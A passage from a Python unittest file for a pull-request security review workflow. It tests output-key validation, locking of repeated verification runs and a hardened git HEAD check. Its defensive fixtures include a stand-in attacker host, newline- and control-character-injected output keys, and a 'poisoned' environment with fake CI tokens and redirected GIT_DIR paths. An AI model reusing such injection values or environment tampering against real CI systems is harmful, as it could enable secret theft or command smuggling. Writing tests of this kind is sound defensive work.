    self.assertNotIn("attacker.example", sugg.summary)
    self.assertIn("&#47;approve", sugg.summary)
    self.assertIn("&#64;security-team", sugg.summary)

  # -------------------------------------------------------------------------
  # REQ-0008.5: CI Output Validation
  # -------------------------------------------------------------------------
  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0008
  def test_req_0008_preflight_ci_output_validates_values_and_key_pattern(
      self,
  ) -> None:
    trigger = TriggerEvent(
        event_type="pull_request_review_comment", change_id="123",
        comment_id="c100", finding_id="find_out", actor="alice",
        actor_association="COLLABORATOR",
    )

    for label, reply_id in (
        ("lf", "line1\nline2"),
        ("cr", "line1\rline2"),
        ("crlf", "line1\r\nline2"),
        ("tab", "col1\tcol2"),
    ):
      with self.subTest(allowed=label):
        host = InMemoryRepoHost(change_context=self.change_ctx)
        reply = make_comment(reply_id, kind="reply")
        with patch.object(host, "reply_to_comment", return_value=reply):
          outcome = Workflow(host, self.launcher, self.config).run_preflight(
              trigger
          )
        self.assertTrue(outcome.should_run)
        self.assertEqual(host.emitted_outputs["should_run"], "true")
        self.assertEqual(host.emitted_outputs["verify_reply_id"], reply_id)

    for bad_val in (
        "val\x00null", "val\x07bell", "val\x1b[31mcolor", "val\x7fdel",
        ["not", "primitive"],
    ):
      with self.subTest(rejected=bad_val):
        host = InMemoryRepoHost(change_context=self.change_ctx)
        bad_reply = Comment(
            comment_id=bad_val, url="https://inmemory.repo/reply",
            kind="reply", is_bot_comment=True,
        )
        with patch.object(host, "reply_to_comment", return_value=bad_reply):
          with self.assertRaises(InvalidOutputError):
            Workflow(host, self.launcher, self.config).run_preflight(trigger)

    for valid_key in ("should_run", "verify_reply_id", "step-1.out"):
      with self.subTest(valid_key=valid_key):
        self.assertIsNotNone(OUTPUT_KEY_PATTERN.match(valid_key))
    for bad_key in (
        "", "bad key", "bad=key", "bad\nkey", "should_run\n", "bad\x00key"
    ):
      with self.subTest(bad_key=bad_key):
        self.assertIsNone(OUTPUT_KEY_PATTERN.match(bad_key))

  # -------------------------------------------------------------------------
  # Cross-Cutting Lifecycle: run_verify -> run_preflight Re-Verification
  # -------------------------------------------------------------------------
  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0004
  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0008
  def test_req_0004_run_verify_then_preflight_full_reverification_lifecycle(
      self,
  ) -> None:
    store = InMemoryArtifactStore(
        {
            f"finding_00{idx}": single_finding_sarif(
                f"finding_00{idx}", "src/app.py"
            )
            for idx in (1, 2, 3)
        },
        default_change_id="123",
    )
    wf = Workflow(self.host, self.launcher, self.config, artifact_store=store)
    trigger = TriggerEvent(
        event_type="pull_request_review_comment", change_id="123",
        comment_id="c100", finding_id="finding_001", actor="alice",
        actor_association="COLLABORATOR",
    )

    # 1. LauncherError posts failed tag releasing lock -> preflight allows retry.
    self.launcher.verify.side_effect = LauncherError("Transient crash")
    self.assertEqual(
        wf.run_verify("c100", "finding_001").status, VerifyStatus.ERROR
    )
    p1 = wf.run_preflight(trigger)
    self.assertTrue(p1.should_run)
    self.assertIsNotNone(p1.verify_reply_id)

    # 2. All completed verdicts (DISMISSED, VERIFIED, OPEN) block subsequent
    #    preflight requests and post a reply linking to the existing verdict.
    self.launcher.verify.side_effect = None
    for idx, (status_str, expected_enum) in enumerate(
        (
            ("DISMISSED", VerifyStatus.DISMISSED),
            ("VERIFIED", VerifyStatus.VERIFIED),
            ("OPEN", VerifyStatus.OPEN),
        ),
        start=1,
    ):
      fid = f"finding_00{idx}"
      with self.subTest(status=status_str):
        self.launcher.verify.return_value = iter([
            make_verify_outcome(fid, status=status_str)
        ])
        self.assertEqual(
            wf.run_verify("c100", fid).status, expected_enum
        )
        replies_before = len(self.host.replies)
        p_done = wf.run_preflight(
            TriggerEvent(
                event_type="pull_request_review_comment", change_id="123",
                comment_id="c100", finding_id=fid, actor="alice",
                actor_association="COLLABORATOR",
            )
        )
        self.assertFalse(p_done.should_run)
        self.assertIsNone(p_done.verify_reply_id)
        self.assertIn("already verified", p_done.reason)
        self.assertEqual(len(self.host.replies), replies_before + 1)
        self.assertIn(f"already verified (`{status_str}`)", self.host.replies[-1][1])


class TestWorkspaceHeadSubprocessGuards(WorkflowCaseBase):
  """Tests hardened git HEAD verification strictly via Workflow.run_find()."""

  patch_git_head = False

  def make_single_finding_launcher(self) -> MagicMock:
    launcher = MagicMock(spec=Launcher)
    launcher.find.return_value = make_find_outcome(
        single_finding_sarif(
            "finding-002", "src/db/query.py", rule_id="CWE-89",
            message="SQL Injection", start_line=2,
        ),
        ("finding-002",),
    )
    launcher.fix.return_value = iter([
        make_fix_outcome(
            "finding-002",
            single_hunk_diff(
                "src/db/query.py", 2, ("  return db.execute(sql)",),
                ("  return db.execute(sql, ())",), include_git_header=False,
            ),
        )
    ])
    return launcher

  def assert_head_downgrade(
      self, host: InMemoryRepoHost, outcome: WorkflowFindOutcome
  ) -> None:
    self.assertTrue(outcome.ok)
    self.assertEqual(len(host.posted_suggestions), 1)
    sugg = host.posted_suggestions[0]
    self.assertIsNone(sugg.replacement)
    self.assertEqual(sugg.file_path, "src/db/query.py")
    self.assertIsNone(sugg.line)
    self.assertIsNone(sugg.start_line)
    self.assertIn("downgraded to plain comment", sugg.summary)
    self.assertIn(
        "local workspace commit does not match PR head SHA", sugg.summary
    )
    posted_comment = [
        c for c in host.list_existing_comments()
        if c.finding_id == "finding-002"
    ][0]
    self.assertEqual(
        summary_cell(host.current_summary, "finding-002"),
        f"[{CELL_PATCH}]({posted_comment.url})",
    )

  def _patch_rev_parse(
      self,
      *,
      return_value: Any = None,
      side_effect: Any = None,
  ):
    """Intercepts only `git rev-parse` calls while leaving `git apply` real."""
    real_run = subprocess.run
    recorded: list[tuple[tuple[Any, ...], dict[str, Any]]] = []

    def _dispatch(*args: Any, **kwargs: Any) -> Any:
      cmd = args[0] if args else kwargs.get("args", ())
      if isinstance(cmd, (list, tuple)) and "rev-parse" in cmd:
        recorded.append((args, kwargs))
        if side_effect is not None:
          if isinstance(side_effect, BaseException):
            raise side_effect
          return side_effect(*args, **kwargs)
        return return_value
      return real_run(*args, **kwargs)

    return patch("subprocess.run", side_effect=_dispatch), recorded

  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0002
  # Governing: docs/adr/ADR-0003.md
  def test_req_0002_run_find_checks_head_with_hardened_cmd_timeout_and_env(
      self,
  ) -> None:
    poisoned_env = {
        "PATH": "/opt/bin:/usr/bin:/bin",
        "HOME": "/home/runner",
        "GITHUB_TOKEN": "ghs_secret_token",
        "CI_JOB_TOKEN": "glpat_secret_token",
        "GIT_DIR": "/evil/git/dir",
        "GIT_WORK_TREE": "/evil/work/tree",
    }
    host = InMemoryRepoHost(change_context=self.change_ctx)
    launcher = self.make_single_finding_launcher()

    rev_parse_patch, recorded = self._patch_rev_parse(
        return_value=completed_git_head(VALID_HEAD_SHA)
    )
    with patch.dict(os.environ, poisoned_env, clear=True):
      with rev_parse_patch:
        outcome = Workflow(host, launcher, self.config).run_find()

    self.assertTrue(outcome.ok)
    self.assertEqual(len(host.posted_suggestions), 1)
    self.assertIsNotNone(host.posted_suggestions[0].replacement)
    posted_comment = [
        c for c in host.list_existing_comments()
        if c.finding_id == "finding-002"
    ][0]
    self.assertEqual(
        summary_cell(host.current_summary, "finding-002"),
        f"[{CELL_SUGGESTED}]({posted_comment.url})",
    )

    self.assertEqual(len(recorded), 1)
    call_args, call_kwargs = recorded[0]
    self.assertEqual(
        call_args[0],
        ["git", "-c", "core.fsmonitor=false", "rev-parse", "--verify", "HEAD"],
    )
    self.assertEqual(call_kwargs["cwd"], str(self.workspace))
    self.assertEqual(call_kwargs["timeout"], 30)
    self.assertTrue(call_kwargs["capture_output"])
    self.assertTrue(call_kwargs["text"])
    self.assertTrue(call_kwargs["check"])

    env = call_kwargs["env"]
    for key, val in {
        "PATH": "/opt/bin:/usr/bin:/bin",
        "HOME": "/home/runner",
        "LANG": "C.UTF-8",
        "GIT_TERMINAL_PROMPT": "0",
        "GIT_CONFIG_NOSYSTEM": "1",
        "GIT_CONFIG_GLOBAL": "/dev/null",
        "GIT_OPTIONAL_LOCKS": "0",
    }.items():
      self.assertEqual(env[key], val)
    for forbidden in (
        "GITHUB_TOKEN", "CI_JOB_TOKEN", "GIT_DIR", "GIT_WORK_TREE"
    ):
      self.assertNotIn(forbidden, env)

  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0002
  def test_req_0002_run_find_downgrades_on_git_errors_propagates_other(
      self,
  ) -> None:
    for exc in (
        FileNotFoundError("git not found"),
        subprocess.TimeoutExpired(cmd=["git"], timeout=30),
        subprocess.CalledProcessError(returncode=128, cmd=["git"]),
    ):
      with self.subTest(exc=type(exc).__name__):
        host = InMemoryRepoHost(change_context=self.change_ctx)
        launcher = self.make_single_finding_launcher()
        rev_parse_patch, _ = self._patch_rev_parse(side_effect=exc)
        with rev_parse_patch:
          outcome = Workflow(host, launcher, self.config).run_find()
        self.assert_head_downgrade(host, outcome)

    host_err = InMemoryRepoHost(change_context=self.change_ctx)
    launcher_err = self.make_single_finding_launcher()
    rev_parse_patch, _ = self._patch_rev_parse(
        side_effect=RuntimeError("unexpected")
    )
    with rev_parse_patch:
      with self.assertRaises(RuntimeError):
        Workflow(host_err, launcher_err, self.config).run_find()

  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0002
  def test_req_0002_run_find_downgrades_on_mismatched_or_invalid_git_head(
      self,
  ) -> None:
    for label, stdout in (
        ("sha-mismatch", f"{'f' * 40}\n"),
        ("empty", ""),
        ("non-hex", "not-a-sha\n"),
        ("extra-line", f"{VALID_HEAD_SHA}\nextra\n"),
    ):
      with self.subTest(label=label):
        host = InMemoryRepoHost(change_context=self.change_ctx)
        launcher = self.make_single_finding_launcher()
        completed = subprocess.CompletedProcess(
            args=["git"], returncode=0, stdout=stdout, stderr=""
        )
        rev_parse_patch, _ = self._patch_rev_parse(return_value=completed)
        with rev_parse_patch:
          outcome = Workflow(host, launcher, self.config).run_find()
        self.assert_head_downgrade(host, outcome)


if __name__ == "__main__":
  unittest.main()
